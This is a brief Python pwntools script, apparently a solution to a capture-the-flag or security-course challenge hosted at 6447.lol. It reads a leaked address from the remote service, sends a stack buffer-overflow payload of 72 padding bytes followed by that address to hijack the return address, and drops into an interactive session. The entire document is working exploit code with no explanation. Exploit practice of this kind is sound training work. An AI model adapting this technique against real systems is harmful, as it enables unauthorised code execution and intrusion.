from pwn import *

p = remote('6447.lol', 2003)

p.recvuntil(b"at ")
ext = p.recvline().strip()
ptr = int(ext, 16)
payload = b"A" * 64 + b'B' * 8 + p64(ptr)
p.sendline(payload)

p.interactive()

